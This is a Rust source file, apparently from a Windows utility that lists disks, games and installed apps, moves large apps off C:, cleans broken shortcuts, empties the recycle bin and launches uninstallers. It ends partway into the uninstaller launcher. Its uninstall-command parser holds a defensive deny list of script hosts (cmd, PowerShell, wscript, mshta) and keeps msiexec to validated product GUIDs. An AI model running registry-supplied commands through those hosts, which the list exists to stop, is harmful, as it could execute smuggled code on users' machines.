use crate::exec::{self, ComStaGuard};
use crate::model::{AppInfo, DiskInfo};
use crate::util::{
    canonical_key, expand_env, fmt_size, has_reparse_ancestor_or_self, is_fixed_drive_letter,
    is_reparse_point, to_mb,
};
use std::collections::HashSet;
use std::ffi::OsString;
use std::os::windows::ffi::OsStrExt;
use std::path::{Path, PathBuf};
use windows::core::{Interface, HSTRING, PCWSTR};
use windows::Win32::System::Com::{CoCreateInstance, IPersistFile, CLSCTX_INPROC_SERVER, STGM_READ};
use windows::Win32::UI::Shell::{IShellLinkW, ShellExecuteExW, ShellLink, SHELLEXECUTEINFOW, SLGP_RAWPATH};
use winreg::enums::*;
use winreg::RegKey;

#[link(name = "kernel32")]
extern "system" {
    fn GetLogicalDrives() -> u32;
    fn GetDiskFreeSpaceExW(
        dir: *const u16,
        free_avail: *mut u64,
        total: *mut u64,
        total_free: *mut u64,
    ) -> i32;
    fn GetVolumeInformationW(
        root: *const u16,
        vol_name: *mut u16,
        vol_size: u32,
        serial: *mut u32,
        max_comp: *mut u32,
        flags: *mut u32,
        fs_name: *mut u16,
        fs_size: u32,
    ) -> i32;
}

fn wide(s: &str) -> Vec<u16> {
    OsString::from(s).encode_wide().chain(Some(0)).collect()
}

/// 严格查询固定本地磁盘文件系统与容量（检查 GetVolumeInformationW 返回值，失败返回 None）
pub fn disk_space_bytes(drive: &str) -> Option<(String, u64, u64)> {
    let letter = drive.trim().trim_end_matches('\\').trim_end_matches(':');
    if letter.len() != 1 {
        return None;
    }
    let ch = letter.chars().next()?.to_ascii_uppercase();
    if !ch.is_ascii_alphabetic() || !is_fixed_drive_letter(ch) {
        return None;
    }
    let root = format!("{}:\\", ch);
    let w = wide(&root);
    let (mut free_avail, mut total, mut total_free) = (0u64, 0u64, 0u64);
    let ok = unsafe {
        GetDiskFreeSpaceExW(w.as_ptr(), &mut free_avail, &mut total, &mut total_free)
    };
    if ok == 0 || total == 0 {
        return None;
    }
    let mut fs_buf = [0u16; 64];
    let mut name_buf = [0u16; 128];
    let (mut serial, mut max_comp, mut flags) = (0u32, 0u32, 0u32);
    let vol_ok = unsafe {
        GetVolumeInformationW(
            w.as_ptr(),
            name_buf.as_mut_ptr(),
            name_buf.len() as u32,
            &mut serial,
            &mut max_comp,
            &mut flags,
            fs_buf.as_mut_ptr(),
            fs_buf.len() as u32,
        )
    };
    if vol_ok == 0 {
        return None;
    }
    let fs_len = fs_buf.iter().position(|&c| c == 0).unwrap_or(fs_buf.len());
    let fs = String::from_utf16_lossy(&fs_buf[..fs_len]).trim().to_string();
    if fs.is_empty() {
        return None;
    }
    Some((fs, total, free_avail))
}

pub fn disks() -> Vec<DiskInfo> {
    let mask = unsafe { GetLogicalDrives() };
    let mut out = Vec::new();
    for i in 0..26 {
        if mask & (1 << i) == 0 {
            continue;
        }
        let letter = (b'A' + i as u8) as char;
        let Some((fs, total, free)) = disk_space_bytes(&letter.to_string()) else {
            continue;
        };
        out.push(DiskInfo {
            drive: format!("{}:", letter),
            fs,
            total_gb: (total as f64 / 1073741824.0 * 10.0).round() / 10.0,
            free_gb: (free as f64 / 1073741824.0 * 10.0).round() / 10.0,
            used_gb: (total.saturating_sub(free) as f64 / 1073741824.0 * 10.0).round() / 10.0,
        });
    }
    out
}

pub fn open_in_explorer(path: &str) -> Result<(), String> {
    let clean = crate::util::validate_local_abs_path(path)?;
    let p = Path::new(&clean);
    if !p.exists() {
        return Err(format!("路径不存在：{}", clean));
    }
    let (file, params) = if p.is_file() {
        ("explorer.exe".to_string(), format!("/select,\"{}\"", clean))
    } else {
        ("explorer.exe".to_string(), format!("\"{}\"", clean))
    };
    let verb = wide("open");
    let f = wide(&file);
    let a = wide(&params);
    let mut info: SHELLEXECUTEINFOW = unsafe { std::mem::zeroed() };
    info.cbSize = std::mem::size_of::<SHELLEXECUTEINFOW>() as u32;
    info.lpVerb = PCWSTR(verb.as_ptr());
    info.lpFile = PCWSTR(f.as_ptr());
    info.lpParameters = PCWSTR(a.as_ptr());
    info.nShow = 1;
    unsafe { ShellExecuteExW(&mut info) }.map_err(|e| e.to_string())
}

fn is_valid_steam_library(root: &Path) -> bool {
    let sa = root.join("steamapps");
    if !sa.is_dir() || has_reparse_ancestor_or_self(&sa) {
        return false;
    }
    if sa.join("libraryfolders.vdf").is_file() {
        return true;
    }
    std::fs::read_dir(&sa)
        .ok()
        .map(|rd| {
            rd.flatten().any(|e| {
                let n = e.file_name().to_string_lossy().to_lowercase();
                n.starts_with("appmanifest_") && n.ends_with(".acf")
            })
        })
        .unwrap_or(false)
}

/// 动态探测 Steam 根目录及经校验的 libraryfolders.vdf 游戏库目录
pub fn steam_libraries() -> Vec<PathBuf> {
    let mut roots: Vec<PathBuf> = Vec::new();
    let mut seen: HashSet<String> = HashSet::new();
    let mut add_if_valid = |p: PathBuf| {
        if is_valid_steam_library(&p) && seen.insert(canonical_key(&p)) {
            roots.push(p);
        }
    };

    if let Ok(hkcu) = RegKey::predef(HKEY_CURRENT_USER).open_subkey(r"Software\Valve\Steam") {
        if let Ok(sp) = hkcu.get_value::<String, _>("SteamPath") {
            add_if_valid(PathBuf::from(sp.replace('/', "\\")));
        }
    }
    if let Ok(hklm) = RegKey::predef(HKEY_LOCAL_MACHINE).open_subkey(r"SOFTWARE\WOW6432Node\Valve\Steam") {
        if let Ok(sp) = hklm.get_value::<String, _>("InstallPath") {
            add_if_valid(PathBuf::from(sp));
        }
    }
    drop(add_if_valid);

    let initial = roots.clone();
    for r in initial {
        let vdf = r.join("steamapps").join("libraryfolders.vdf");
        let Ok(txt) = std::fs::read_to_string(&vdf) else {
            continue;
        };
        for line in txt.lines() {
            let trimmed = line.trim();
            if let Some(rest) = trimmed.strip_prefix("\"path\"") {
                let val = rest.trim().trim_matches('"').replace("\\\\", "\\");
                if !val.is_empty() {
                    let p = PathBuf::from(val);
                    if is_valid_steam_library(&p) && seen.insert(canonical_key(&p)) {
                        roots.push(p);
                    }
                }
            }
        }
    }
    roots
}

fn is_valid_wechat_v3_root(p: &Path) -> bool {
    if !p.is_dir() || has_reparse_ancestor_or_self(p) {
        return false;
    }
    p.join("All Users").is_dir()
        || std::fs::read_dir(p)
            .ok()
            .map(|rd| rd.flatten().any(|e| e.path().join("FileStorage").is_dir()))
            .unwrap_or(false)
}

fn is_valid_wechat_v4_root(p: &Path) -> bool {
    if !p.is_dir() || has_reparse_ancestor_or_self(p) {
        return false;
    }
    p.join("all_users").is_dir()
        || std::fs::read_dir(p)
            .ok()
            .map(|rd| rd.flatten().any(|e| e.path().join("db_storage").is_dir()))
            .unwrap_or(false)
}

pub fn wechat_roots() -> (Vec<PathBuf>, Vec<PathBuf>) {
    let mut v3_roots = Vec::new();
    let mut v4_roots = Vec::new();
    let mut seen = HashSet::new();

    let doc_dir = dirs::document_dir()
        .or_else(|| std::env::var("USERPROFILE").ok().map(|u| PathBuf::from(u).join("Documents")));
    if let Some(ref d) = doc_dir {
        let p = d.join("WeChat Files");
        if is_valid_wechat_v3_root(&p) && seen.insert(canonical_key(&p)) {
            v3_roots.push(p);
        }
        let p4 = d.join("xwechat_files");
        if is_valid_wechat_v4_root(&p4) && seen.insert(canonical_key(&p4)) {
            v4_roots.push(p4);
        }
    }
    if let Ok(appdata) = std::env::var("APPDATA") {
        let ini = PathBuf::from(&appdata).join(r"Tencent\WeChat\All Users\config\3ebffe94.ini");
        if let Ok(bytes) = std::fs::read(&ini) {
            let txt = String::from_utf8_lossy(&bytes);
            let line = txt.trim().trim_matches('\0').trim();
            if !line.is_empty() && !line.eq_ignore_ascii_case("MyDocument:") {
                let base = PathBuf::from(line);
                let cand = if base.join("WeChat Files").is_dir() {
                    base.join("WeChat Files")
                } else {
                    base
                };
                if is_valid_wechat_v3_root(&cand) && seen.insert(canonical_key(&cand)) {
                    v3_roots.push(cand);
                }
            }
        }
        let xcfg = PathBuf::from(&appdata).join(r"Tencent\xwechat\config");
        if let Ok(rd) = std::fs::read_dir(&xcfg) {
            for e in rd.flatten() {
                let ep = e.path();
                if ep.extension().and_then(|s| s.to_str()).map(|s| s.eq_ignore_ascii_case("ini")) != Some(true) {
                    continue;
                }
                let Ok(bytes) = std::fs::read(&ep) else { continue };
                for raw in String::from_utf8_lossy(&bytes).lines() {
                    let s = raw.trim().trim_matches('\0').trim();
                    if s.len() < 4 || s.as_bytes().get(1) != Some(&b':') {
                        continue;
                    }
                    let base = PathBuf::from(s);
                    let cand = if base.join("xwechat_files").is_dir() {
                        base.join("xwechat_files")
                    } else {
                        base
                    };
                    if is_valid_wechat_v4_root(&cand) && seen.insert(canonical_key(&cand)) {
                        v4_roots.push(cand);
                    }
                }
            }
        }
    }
    (v3_roots, v4_roots)
}

fn steam_apps() -> Vec<AppInfo> {
    let mut out = Vec::new();
    for lib in steam_libraries() {
        let sa = lib.join("steamapps");
        let Ok(rd) = std::fs::read_dir(&sa) else { continue };
        for entry in rd.flatten() {
            let fname = entry.file_name().to_string_lossy().to_lowercase();
            if !fname.starts_with("appmanifest_") || !fname.ends_with(".acf") {
                continue;
            }
            let Ok(txt) = std::fs::read_to_string(entry.path()) else { continue };
            let (mut appid, mut name, mut installdir, mut size_bytes) =
                (String::new(), String::new(), String::new(), 0u64);
            for line in txt.lines() {
                let parts: Vec<&str> = line.split('"').collect();
                if parts.len() >= 4 {
                    match parts[1] {
                        "appid" => appid = parts[3].trim().to_string(),
                        "name" => name = parts[3].trim().to_string(),
                        "installdir" => installdir = parts[3].trim().to_string(),
                        "SizeOnDisk" => size_bytes = parts[3].trim().parse().unwrap_or(0),
                        _ => {}
                    }
                }
            }
            if name.is_empty() || installdir.is_empty() {
                continue;
            }
            let valid_appid = !appid.is_empty() && appid.bytes().all(|b| b.is_ascii_digit());
            let loc = sa.join("common").join(&installdir);
            if !loc.is_dir() {
                continue;
            }
            let loc_str = loc.to_string_lossy().to_string();
            let drive = loc_str.get(..2).unwrap_or("").to_uppercase();
            let is_j = is_reparse_point(&loc);
            let can_move = !is_j && drive == "C:" && to_mb(size_bytes) >= 150.0;
            out.push(AppInfo {
                id: if valid_appid {
                    format!("steam:{}", appid)
                } else {
                    format!("steam:dir:{}", installdir)
                },
                name,
                publisher: "Steam".into(),
                version: String::new(),
                location: loc_str,
                size_mb: to_mb(size_bytes),
                size_text: if size_bytes > 0 { fmt_size(size_bytes) } else { "未知".into() },
                drive: drive.clone(),
                can_move,
                can_uninstall: valid_appid,
                uninstall_hint: if valid_appid {
                    "将调用 Steam 官方卸载窗口".into()
                } else {
                    String::new()
                },
                reason: if is_j {
                    "已搬家到其他盘".into()
                } else if drive != "C:" {
                    format!("已在 {} 盘，无需搬家", drive)
                } else {
                    "Steam 游戏 · 搬家前请确认未在更新".into()
                },
                source: "steam".into(),
                is_junction: is_j,
                estimated: false,
            });
        }
    }
    out
}

fn epic_apps() -> Vec<AppInfo> {
    let mut out = Vec::new();
    let dir = PathBuf::from(r"C:\ProgramData\Epic\EpicGamesLauncher\Data\Manifests");
    let Ok(rd) = std::fs::read_dir(&dir) else { return out };
    for entry in rd.flatten() {
        let p = entry.path();
        if p.extension().and_then(|s| s.to_str()) != Some("item") {
            continue;
        }
        let Ok(txt) = std::fs::read_to_string(&p) else { continue };
        let Ok(v) = serde_json::from_str::<serde_json::Value>(&txt) else { continue };
        let name = v.get("DisplayName").and_then(|s| s.as_str()).unwrap_or("").trim().to_string();
        let loc = v.get("InstallLocation").and_then(|s| s.as_str()).unwrap_or("").trim().to_string();
        let size_bytes = v.get("InstallSize").and_then(|n| n.as_u64()).unwrap_or(0);
        if name.is_empty() || loc.is_empty() || !Path::new(&loc).is_dir() {
            continue;
        }
        let drive = loc.get(..2).unwrap_or("").to_uppercase();
        let is_j = is_reparse_point(Path::new(&loc));
        let can_move = !is_j && drive == "C:" && to_mb(size_bytes) >= 150.0;
        let app_ver = v.get("AppVersionString").and_then(|s| s.as_str()).unwrap_or("").trim().to_string();
        let app_key = v.get("AppName").and_then(|s| s.as_str()).unwrap_or(&name).trim().to_string();
        out.push(AppInfo {
            id: format!("epic:{}", app_key),
            name,
            publisher: "Epic Games".into(),
            version: app_ver,
            location: loc,
            size_mb: to_mb(size_bytes),
            size_text: if size_bytes > 0 { fmt_size(size_bytes) } else { "未知".into() },
            drive: drive.clone(),
            can_move,
            can_uninstall: false,
            uninstall_hint: "请在 Epic 客户端中卸载".into(),
            reason: if is_j {
                "已搬家到其他盘".into()
            } else if drive != "C:" {
                format!("已在 {} 盘，无需搬家", drive)
            } else {
                "Epic 游戏 · 退出客户端后可搬家".into()
            },
            source: "epic".into(),
            is_junction: is_j,
            estimated: false,
        });
    }
    out
}

/// 高风险系统组件 / 云同步 / 浏览器 / 驱动目录（保守禁止搬家）
pub fn high_risk_move_app_reason(loc: &str) -> Option<&'static str> {
    let low = loc.to_lowercase().replace('/', "\\");
    const BLOCKED_HINTS: &[(&str, &str)] = &[
        (r"\package cache", "安装包缓存目录，移动会导致软件无法修复或卸载"),
        (r"\windowsapps", "UWP 应用容器目录，禁止手动目录联接"),
        (r"\windows defender", "系统安全组件，禁止迁移"),
        (r"\microsoft onedrive", "OneDrive 云同步组件，使用目录联接极易损坏同步"),
        (r"\onedrive", "云同步目录，禁止搬家"),
        (r"\microsoft\edge", "Edge 与系统 WebView2 紧密耦合，保守禁止迁移"),
        (r"\microsoft\copilot", "系统内置组件，保守禁止迁移"),
        (r"\google\chrome", "Chrome 更新服务依赖固定 ACL，保守禁止迁移"),
        (r"\mozilla firefox", "浏览器维护服务依赖固定路径，保守禁止迁移"),
        (r"\microsoft visual studio", "Visual Studio 含大量系统服务与 SDK 注册，保守禁止迁移"),
        (r"\common files", "公共共享组件目录，禁止迁移"),
        (r"\nvidia corporation", "显卡驱动组件，禁止迁移"),
        (r"\amd\", "显卡驱动组件，禁止迁移"),
        (r"\intel\", "硬件驱动组件，禁止迁移"),
        (r"\realtek", "声卡/网卡驱动组件，禁止迁移"),
        (r"\dolby", "音频驱动与音效组件，禁止迁移"),
        (r"\dts", "音频驱动与音效组件，禁止迁移"),
        (r"\waves", "音频驱动与音效组件，禁止迁移"),
        (r"\nahimic", "音频驱动与音效组件，禁止迁移"),
        (r"\synaptics", "触控板驱动组件，禁止迁移"),
        (r"\elantech", "触控板驱动组件，禁止迁移"),
        (r"\huorong", "系统安全防护软件，禁止迁移"),
        (r"\sogouinput", "系统输入法组件，保守禁止迁移"),
        (r"\baiduinput", "系统输入法组件，保守禁止迁移"),
        (r"\qqpinyin", "系统输入法组件，保守禁止迁移"),
        (r"\wetype", "系统输入法组件，保守禁止迁移"),
        (r"\anticheatexpert", "内核反作弊组件，迁移可能导致游戏无法启动或异常"),
        (r"\riot vanguard", "内核反作弊组件，迁移可能导致游戏无法启动"),
        (r"\easyanticheat", "反作弊服务组件，保守禁止迁移"),
        (r"\battleye", "反作弊服务组件，保守禁止迁移"),
        (r"\faceit ac", "内核反作弊组件，禁止迁移"),
        (r"\gameguard", "游戏反作弊保护组件，保守禁止迁移"),
        (r"\nprotect", "反作弊保护组件，保守禁止迁移"),
    ];
    for (needle, reason) in BLOCKED_HINTS {
        if low.contains(needle) {
            return Some(reason);
        }
    }
    None
}

const UNINSTALL_KEYS: [&str; 3] = [
    r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall",
    r"SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall",
    r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall",
];

fn enum_uninstall_tagged(cb: &mut dyn FnMut(&str, &RegKey, &str)) {
    let roots = [
        ("hklm", RegKey::predef(HKEY_LOCAL_MACHINE), UNINSTALL_KEYS[0]),
        ("hklm32", RegKey::predef(HKEY_LOCAL_MACHINE), UNINSTALL_KEYS[1]),
        ("hkcu", RegKey::predef(HKEY_CURRENT_USER), UNINSTALL_KEYS[2]),
    ];
    for (tag, root, path) in roots {
        let Ok(key) = root.open_subkey(path) else { continue };
        for name in key.enum_keys().flatten() {
            if let Ok(sub) = key.open_subkey(&name) {
                cb(tag, &sub, &name);
            }
        }
    }
}

fn enum_uninstall(cb: &mut dyn FnMut(&RegKey, &str)) {
    enum_uninstall_tagged(&mut |_, sub, name| cb(sub, name));
}

fn is_braced_guid(s: &str) -> bool {
    let b = s.as_bytes();
    if b.len() != 38 || b[0] != b'{' || b[37] != b'}' {
        return false;
    }
    for (idx, &ch) in b[1..37].iter().enumerate() {
        let hyphen = matches!(idx, 8 | 13 | 18 | 23);
        if hyphen {
            if ch != b'-' {
                return false;
            }
        } else if !ch.is_ascii_hexdigit() {
            return false;
        }
    }
    true
}

fn resolve_uninstall_command(sub: &RegKey, subkey_name: &str) -> Option<(String, bool)> {
    if sub.get_value::<u32, _>("NoRemove").unwrap_or(0) == 1 {
        return None;
    }
    let raw = read_str(sub, "UninstallString").trim().to_string();
    if !raw.is_empty() {
        return Some((raw, false));
    }
    let quiet = read_str(sub, "QuietUninstallString").trim().to_string();
    if !quiet.is_empty() {
        return Some((quiet, true));
    }
    if sub.get_value::<u32, _>("WindowsInstaller").unwrap_or(0) == 1 && is_braced_guid(subkey_name) {
        return Some((format!("msiexec.exe /X{}", subkey_name), false));
    }
    None
}

fn read_str(k: &RegKey, name: &str) -> String {
    k.get_value::<String, _>(name).unwrap_or_default()
}

fn normalize_install_loc(raw: &str) -> String {
    let s = raw.trim().trim_matches('"').trim();
    if s.is_empty() {
        return String::new();
    }
    expand_env(s).replace('/', "\\").trim_end_matches('\\').to_string()
}

pub fn installed_apps() -> Vec<AppInfo> {
    let mut out: Vec<AppInfo> = Vec::new();
    let mut seen_loc: HashSet<String> = HashSet::new();

    for app in steam_apps().into_iter().chain(epic_apps()) {
        seen_loc.insert(canonical_key(Path::new(&app.location)));
        out.push(app);
    }

    enum_uninstall_tagged(&mut |tag, sub, subkey_name| {
        let name = read_str(sub, "DisplayName").trim().to_string();
        if name.is_empty() || sub.get_value::<u32, _>("SystemComponent").unwrap_or(0) == 1 {
            return;
        }
        let (can_uninstall, uninstall_hint) = match resolve_uninstall_command(sub, subkey_name) {
            Some((raw, is_quiet)) => match split_uninstall_command(&raw) {
                Ok(_) if is_quiet => (true, "将调用该软件登记的静默卸载入口，确认后再启动".into()),
                Ok(_) => (true, "将启动该软件自带的官方卸载程序".into()),
                Err(why) => (false, why),
            },
            None => (false, "未登记直接卸载入口，可在 Windows「已安装的应用」中移除".into()),
        };
        // 保守：仅信任显式登记的 InstallLocation（不从图标路径猜测父目录）
        let loc = normalize_install_loc(&read_str(sub, "InstallLocation"));
        let size_kb = sub.get_value::<u32, _>("EstimatedSize").unwrap_or(0) as u64;
        let bytes = size_kb * 1024;
        let drive = if loc.len() >= 2 && loc.as_bytes()[1] == b':' {
            loc[..2].to_uppercase()
        } else {
            String::new()
        };
        let path_obj = Path::new(&loc);
        let exists = !loc.is_empty() && path_obj.is_dir();
        if exists {
            let key = canonical_key(path_obj);
            if !seen_loc.insert(key) {
                return;
            }
        }
        let is_j = exists && is_reparse_point(path_obj);
        let blocked_reason = if !exists {
            None
        } else if let Some(r) = exec::forbidden_reason(&loc) {
            Some(r)
        } else {
            high_risk_move_app_reason(&loc)
        };
        let can_move = exists
            && !is_j
            && blocked_reason.is_none()
            && drive == "C:"
            && to_mb(bytes) >= 150.0;
        let reason = if loc.is_empty() {
            "仅支持官方卸载".to_string()
        } else if !exists {
            "安装目录已不存在，可尝试卸载清理".to_string()
        } else if is_j {
            "已搬家到其他盘".to_string()
        } else if let Some(r) = blocked_reason {
            r.to_string()
        } else if drive != "C:" {
            format!("已在 {} 盘，无需搬家", drive)
        } else if bytes == 0 {
            "大小未知（可点「测大小」）".to_string()
        } else if to_mb(bytes) < 150.0 {
            "占用较小，通常无需搬家".to_string()
        } else {
            "可无损搬家到其他硬盘分区".to_string()
        };
        out.push(AppInfo {
            id: format!("reg:{}:{}", tag, subkey_name),
            name,
            publisher: read_str(sub, "Publisher"),
            version: read_str(sub, "DisplayVersion"),
            location: loc,
            size_mb: to_mb(bytes),
            size_text: if bytes > 0 { fmt_size(bytes) } else { "未知".into() },
            drive,
            can_move,
            can_uninstall,
            uninstall_hint,
            reason,
            source: "registry".into(),
            is_junction: is_j,
            estimated: true,
        });
    });

    out.sort_by(|a, b| {
        b.size_mb
            .partial_cmp(&a.size_mb)
            .unwrap_or(std::cmp::Ordering::Equal)
            .then_with(|| b.can_move.cmp(&a.can_move))
            .then_with(|| a.name.to_lowercase().cmp(&b.name.to_lowercase()))
    });
    out.dedup_by(|a, b| a.name == b.name && a.location.eq_ignore_ascii_case(&b.location));
    out
}

pub fn uninstall_leftovers() -> (usize, Vec<String>) {
    let mut n = 0usize;
    let mut samples = Vec::new();
    enum_uninstall(&mut |sub, _| {
        let name = read_str(sub, "DisplayName").trim().to_string();
        let loc = normalize_install_loc(&read_str(sub, "InstallLocation"));
        if name.is_empty() || loc.len() < 4 || loc.as_bytes().get(1) != Some(&b':') {
            return;
        }
        let root = format!("{}\\", &loc[..2]);
        if !Path::new(&root).exists() {
            return;
        }
        if !Path::new(&loc).exists() {
            n += 1;
            if samples.len() < 12 {
                samples.push(format!("{} → {}", name, loc));
            }
        }
    });
    (n, samples)
}

fn lnk_dirs() -> Vec<PathBuf> {
    let mut v = Vec::new();
    if let Ok(up) = std::env::var("USERPROFILE") {
        v.push(PathBuf::from(up).join("Desktop"));
    }
    v.push(PathBuf::from(r"C:\Users\Public\Desktop"));
    if let Ok(ad) = std::env::var("APPDATA") {
        v.push(PathBuf::from(ad).join(r"Microsoft\Windows\Start Menu\Programs"));
    }
    v.push(PathBuf::from(r"C:\ProgramData\Microsoft\Windows\Start Menu\Programs"));
    v
}

fn resolve_lnk_com(path: &Path) -> Option<String> {
    let link: IShellLinkW = unsafe { CoCreateInstance(&ShellLink, None, CLSCTX_INPROC_SERVER).ok()? };
    let persist: IPersistFile = link.cast().ok()?;
    let h = HSTRING::from(path.as_os_str());
    unsafe { persist.Load(&h, STGM_READ).ok()? };

    let mut buf = [0u16; 1024];
    let mut fd = unsafe { std::mem::zeroed() };
    if unsafe { link.GetPath(&mut buf, &mut fd, SLGP_RAWPATH.0 as u32) }.is_err() {
        return None;
    }
    let len = buf.iter().position(|&c| c == 0)?;
    if len == 0 || len >= buf.len().saturating_sub(1) {
        return None;
    }
    let raw = String::from_utf16_lossy(&buf[..len]).trim().to_string();
    let expanded = expand_env(&raw);
    if expanded.contains('%') {
        return None;
    }
    if expanded.len() >= 3 && expanded.as_bytes()[1] == b':' {
        Some(expanded)
    } else {
        None
    }
}

fn path_definitively_missing(p: &Path) -> bool {
    match std::fs::symlink_metadata(p) {
        Ok(_) => false,
        Err(e) => e.kind() == std::io::ErrorKind::NotFound,
    }
}

/// 返回所有经 COM 核验指向失效目标的 .lnk 文件完整路径（用于安全勾选清理）
pub fn broken_shortcut_paths() -> Vec<(PathBuf, u64, String)> {
    let Ok(_com) = ComStaGuard::enter() else {
        return vec![];
    };
    let mut out = Vec::new();
    for dir in lnk_dirs() {
        if crate::util::has_reparse_ancestor_or_self(&dir) {
            continue;
        }
        for e in walkdir::WalkDir::new(&dir)
            .max_depth(3)
            .follow_links(false)
            .follow_root_links(false)
            .into_iter()
            .filter_entry(|ent| !is_reparse_point(ent.path()))
            .flatten()
        {
            let p = e.path();
            if !e.file_type().is_file() || e.path_is_symlink() {
                continue;
            }
            if p.extension()
                .and_then(|s| s.to_str())
                .map(|s| s.eq_ignore_ascii_case("lnk"))
                != Some(true)
            {
                continue;
            }
            let Some(target) = resolve_lnk_com(p) else {
                continue;
            };
            let root = format!("{}\\", &target[..2]);
            if !Path::new(&root).exists() {
                continue;
            }
            let low = target.to_ascii_lowercase();
            if low.contains("windowsapps") {
                continue;
            }
            let missing_primary = path_definitively_missing(Path::new(&target));
            let alt_exists = if let Some(rest) = low.strip_prefix(r"c:\program files (x86)\") {
                let alt = format!(r"C:\Program Files\{}", &target[target.len() - rest.len()..]);
                !path_definitively_missing(Path::new(&alt))
            } else {
                false
            };
            if missing_primary && !alt_exists {
                let len = std::fs::symlink_metadata(p).map(|m| m.len()).unwrap_or(0);
                out.push((p.to_path_buf(), len, target));
            }
        }
    }
    out
}

#[repr(C)]
struct ShQueryRbInfo {
    cb_size: u32,
    i64_size: i64,
    i64_num_items: i64,
}

#[link(name = "shell32")]
extern "system" {
    fn SHQueryRecycleBinW(psz_root_path: *const u16, p_sh_query_rb_info: *mut ShQueryRbInfo) -> i32;
    fn SHEmptyRecycleBinW(hwnd: *mut std::ffi::c_void, psz_root_path: *const u16, dw_flags: u32) -> i32;
}

const SHERB_NOCONFIRMATION: u32 = 0x0000_0001;
const SHERB_NOPROGRESSUI: u32 = 0x0000_0002;
const SHERB_NOSOUND: u32 = 0x0000_0004;

/// 使用 Windows 官方 Shell API 统计所有磁盘回收站的总字节数与项目数
pub fn query_recycle_bin() -> (u64, u64) {
    let mut info = ShQueryRbInfo {
        cb_size: std::mem::size_of::<ShQueryRbInfo>() as u32,
        i64_size: 0,
        i64_num_items: 0,
    };
    let hr = unsafe { SHQueryRecycleBinW(std::ptr::null(), &mut info) };
    if hr == 0 {
        (info.i64_size.max(0) as u64, info.i64_num_items.max(0) as u64)
    } else {
        (0, 0)
    }
}

/// 使用 Windows 官方 Shell API 安全清空回收站（绝不直接递归遍历 $Recycle.Bin）
pub fn empty_recycle_bin() -> Result<(u64, u64), String> {
    let (before_bytes, before_items) = query_recycle_bin();
    if before_items == 0 && before_bytes == 0 {
        return Ok((0, 0));
    }
    let hr = unsafe {
        SHEmptyRecycleBinW(
            std::ptr::null_mut(),
            std::ptr::null(),
            SHERB_NOCONFIRMATION | SHERB_NOPROGRESSUI | SHERB_NOSOUND,
        )
    };
    let (after_bytes, after_items) = query_recycle_bin();
    if hr == 0 || (after_items == 0 && after_bytes == 0) {
        Ok((
            before_bytes.saturating_sub(after_bytes),
            before_items.saturating_sub(after_items),
        ))
    } else {
        Err(format!("清空回收站未完全成功（错误码 0x{:08X}），请打开回收站检查", hr as u32))
    }
}

fn split_uninstall_command(raw: &str) -> Result<(String, String), String> {
    let expanded = expand_env(raw.trim());
    let s = expanded.trim();
    if s.is_empty() {
        return Err("卸载命令为空".into());
    }
    let (exe, args) = if let Some(rest) = s.strip_prefix('"') {
        let end = rest.find('"').ok_or_else(|| "卸载命令引号不完整".to_string())?;
        (rest[..end].trim().to_string(), rest[end + 1..].trim().to_string())
    } else if s.to_ascii_lowercase().ends_with(".exe") && Path::new(s).is_file() {
        // 常见无引号且含空格的卸载程序路径（如 C:\Program Files\Vendor App\uninstall.exe）
        (s.to_string(), String::new())
    } else {
        let bytes = s.as_bytes();
        let mut found: Option<(String, String)> = None;
        for (idx, b) in bytes.iter().enumerate() {
            if *b == b' ' {
                let cand = s[..idx].trim();
                if cand.to_ascii_lowercase().ends_with(".exe")
                    && (Path::new(cand).is_file() || cand.eq_ignore_ascii_case("msiexec.exe"))
                {
                    found = Some((cand.to_string(), s[idx + 1..].trim().to_string()));
                }
            }
        }
        if let Some(pair) = found {
            pair
        } else if let Some((head, tail)) = s.split_once(char::is_whitespace) {
            (head.trim().to_string(), tail.trim().to_string())
        } else {
            (s.to_string(), String::new())
        }
    };

    let exe_low = exe.to_ascii_lowercase();
    let is_msiexec = exe_low == "msiexec"
        || exe_low == "msiexec.exe"
        || exe_low.ends_with(r"\msiexec.exe");
    if is_msiexec {
        // 严格仅提取校验通过的 MSI 产品 {GUID} 并构造 /X{GUID}，绝不透传原始任意参数或远端 URL
        let guid = args.find('{').and_then(|s_idx| {
            let tail = &args[s_idx..];
            tail.find('}').map(|e_idx| &tail[..=e_idx])
        });
        let Some(g) = guid.filter(|g| is_braced_guid(g)) else {
            return Err("该 MSI 卸载项缺少合法的产品编号，为安全起见请前往 Windows「已安装的应用」卸载".into());
        };
        let sys_root = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into());
        return Ok((format!(r"{}\System32\msiexec.exe", sys_root), format!("/X{}", g)));
    }

    if !exe_low.ends_with(".exe") {
        return Err("该软件的卸载入口不是标准可执行文件，请前往 Windows「设置 → 应用」中卸载".into());
    }
    let fname_low = Path::new(&exe)
        .file_name()
        .and_then(|n| n.to_str())
        .map(|s| s.to_ascii_lowercase())
        .unwrap_or_default();
    if matches!(
        fname_low.as_str(),
        "cmd.exe" | "powershell.exe" | "pwsh.exe" | "wscript.exe" | "cscript.exe" | "mshta.exe"
    ) {
        return Err("该软件通过脚本方式卸载，为安全起见请前往 Windows「设置 → 应用」中卸载".into());
    }
    let ep = Path::new(&exe);
    if !ep.is_file() {
        return Err(format!("找不到官方卸载程序：{}", exe));
    }
    Ok((exe, args))
}

fn shell_open_url_or_runas(verb: &str, file: &str, params: &str) -> Result<(), String> {
    use windows::Win32::UI::Shell::{ShellExecuteExW, SHELLEXECUTEINFOW};
    let w_verb: Vec<u16> = verb.encode_utf16().chain(Some(0)).collect();
    let w_file: Vec<u16> = file.encode_utf16().chain(Some(0)).collect();
    let w_params: Vec<u16> = params.encode_utf16().chain(Some(0)).collect();
    let mut info: SHELLEXECUTEINFOW = unsafe { std::mem::zeroed() };
    info.cbSize = std::mem::size_of::<SHELLEXECUTEINFOW>() as u32;
    info.lpVerb = windows::core::PCWSTR(w_verb.as_ptr());
    info.lpFile = windows::core::PCWSTR(w_file.as_ptr());
    if !params.is_empty() {
        info.lpParameters = windows::core::PCWSTR(w_params.as_ptr());
    }
    info.nShow = 1;
    unsafe { ShellExecuteExW(&mut info) }.map_err(|e| format!("启动系统程序失败（或已取消授权）：{e}"))
}

/// 严格按后端枚举 ID 启动软件官方卸载程序（绝不接收前端传入的任意命令行）
pub fn launch_uninstaller(app_id: &str) -> Result<String, String> {
